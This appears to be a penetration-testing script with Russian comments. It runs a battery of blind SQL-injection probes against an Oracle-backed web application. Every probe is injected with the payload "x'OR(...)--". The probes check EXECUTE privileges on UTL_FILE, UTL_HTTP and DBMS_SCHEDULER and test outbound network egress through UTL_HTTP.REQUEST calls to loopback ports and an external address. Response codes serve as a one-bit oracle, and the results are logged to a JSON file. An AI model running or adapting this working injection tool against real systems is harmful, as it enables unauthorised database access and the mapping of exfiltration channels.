"""Привилегии пакетов и канал выхода (F-14), вторая решающая батарея.

Что выясняем:

  1. Видимость *подпрограмм* в словаре для UTL_FILE и DBMS_SCHEDULER:
     строки с аргументами появляются только у доступных пакетов, то есть
     привилегия EXECUTE у сессии есть. Прежняя формулировка отчёта
     «EXECUTE не выдан» была построена на нечитаемых пробах.
  2. Есть ли у узла БД исходящая сеть: запросы к петле и к самому хосту.
     Если вызов проходит, условие «ответ не пустой» истинно, а сравнение
     кода ответа даёт оракул по одному биту.
  3. Контроль разбора остаётся: несуществующий пакет — ложь.

Запуск: python3 tools/grp/exec_ident5.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8
MAX_PAYLOAD = 100

PROBES = [
    # --- 1. видимость подпрограмм (признак действующего EXECUTE) ------------
    ('UTL_FILE: видны строки аргументов подпрограмм',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS A WHERE A.PACKAGE_NAME='UTL_FILE'"
     " AND A.POSITION=1)"),
    ('UTL_HTTP: видны строки аргументов подпрограмм',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS A WHERE A.PACKAGE_NAME='UTL_HTTP'"
     " AND A.POSITION=1)"),
    ('DBMS_SCHEDULER: видны строки аргументов подпрограмм',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS A WHERE A.PACKAGE_NAME='DBMS_SCHEDULER'"
     " AND A.POSITION=1)"),
    ('контроль: DBMS_SYSTEM не видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS A WHERE A.PACKAGE_NAME='DBMS_SYSTEM')"),
    # --- 2. гранты ----------------------------------------------------------
    ('грант EXECUTE на UTL_HTTP выдан PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.GRANTEE='PUBLIC' AND P.PRIVILEGE='EXECUTE')"),
    ('грант EXECUTE на UTL_FILE выдан PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_FILE'"
     " AND P.GRANTEE='PUBLIC' AND P.PRIVILEGE='EXECUTE')"),
    ('грант EXECUTE на DBMS_UTILITY выдан PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='DBMS_UTILITY'"
     " AND P.GRANTEE='PUBLIC' AND P.PRIVILEGE='EXECUTE')"),
    # --- 3. канал выхода ----------------------------------------------------
    ('сеть: петля 8080, ответ не пустой',
     "UTL_HTTP.REQUEST('http://127.0.0.1:8080/') IS NOT NULL"),
    ('сеть: петля 80, ответ не пустой',
     "UTL_HTTP.REQUEST('http://127.0.0.1:80/') IS NOT NULL"),
    ('сеть: петля 443, ответ не пустой',
     "UTL_HTTP.REQUEST('http://127.0.0.1:443/') IS NOT NULL"),
    ('сеть: петля 8080, код 200',
     "UTL_HTTP.REQUEST('http://127.0.0.1:8080/')=200"),
    ('сеть: петля 8080, код 404',
     "UTL_HTTP.REQUEST('http://127.0.0.1:8080/')=404"),
    ('сеть: петля 8080, код 403',
     "UTL_HTTP.REQUEST('http://127.0.0.1:8080/')=403"),
    ('сеть: петля 1521 (прослушиватель), ответ не пустой',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1521/') IS NOT NULL"),
    ('сеть: внешний адрес с длинным таймаутом (идёт ли соединение)',
     "UTL_HTTP.REQUEST('http://198.51.100.1/',NULL,30) IS NOT NULL"),
]


def raw(cond, timeout=180):
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=timeout)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Строки аргументов подпрограмм видны только у доступных '
                 'пакетов — это признак действующего EXECUTE. Условие '
                 '«ответ не пустой» истинно, если сетевой вызов состоялся; '
                 'сравнение кода ответа даёт оракул по одному биту. Ложь и '
                 'ошибка Oracle приложение отдаёт одинаково.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident5.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
